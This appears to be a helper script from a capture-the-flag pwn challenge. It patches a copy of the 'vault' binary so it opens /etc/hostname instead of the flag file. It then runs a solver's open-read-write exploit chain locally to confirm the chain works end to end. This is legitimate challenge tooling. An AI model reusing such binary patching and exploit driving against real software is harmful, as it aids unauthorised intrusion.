#!/usr/bin/env python3
"""Local proof of the PWN#002 ORW chain.

The real target opens ``/flag/flag.txt``, which does not exist on a normal dev
box, so a plain local run cannot show a successful read: ``open`` fails, the
``read`` is a no-op, and the final ``write`` dumps the stale file-backed page
(``.shstrtab`` text) that happens to live at ``pie+0x4100``.

This script patches the 15 inlined path immediates in ``main`` (each
``mov BYTE PTR [rip+..], imm8`` at vaddr ``0x13b7 + 7*i``; the imm8 is at
``+6``) to encode ``/etc/hostname`` instead -- the same 13-character length --
then runs the solver's ORW chain against the patched copy.  Printing the
hostname proves ``open -> pext fd capture -> read -> write`` end to end.
"""
import importlib.util
import shutil
import types
from pathlib import Path

HERE = Path(__file__).resolve().parent


def main() -> int:
    src = HERE / "vault"
    dst = HERE / "vault_test"
    shutil.copy(src, dst)
    try:
        # .text is mapped identity (LOAD offset 0x1000 == vaddr 0x1000),
        # so vaddr+6 is also the file offset of the imm8 byte.
        addrs = [0x13B7 + 7 * i + 6 for i in range(15)]
        path = b"/etc/hostname\x00\x00"
        assert len(path) == 15
        with open(dst, "r+b") as f:
            for off, b in zip(addrs, path):
                f.seek(off)
                f.write(bytes([b ^ 0x5A]))

        spec = importlib.util.spec_from_file_location("solve", HERE / "solve.py")
        solve = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(solve)
        args = types.SimpleNamespace(
            local=True,
            host="x",
            port=0,
            exe=str(dst),
            ld=str(HERE / "ld-linux-x86-64.so.2"),
            libdir=str(HERE),
        )
        out = solve.exploit_once(args)
    finally:
        dst.unlink(missing_ok=True)

    print("=== local ORW output ===")
    print(repr(out[:128]))
    hostname = Path("/etc/hostname").read_bytes().strip()
    if hostname and hostname in out:
        print(f"[+] local ORW OK: read back /etc/hostname -> {hostname.decode()!r}")
        return 0
    print("[-] local ORW failed")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
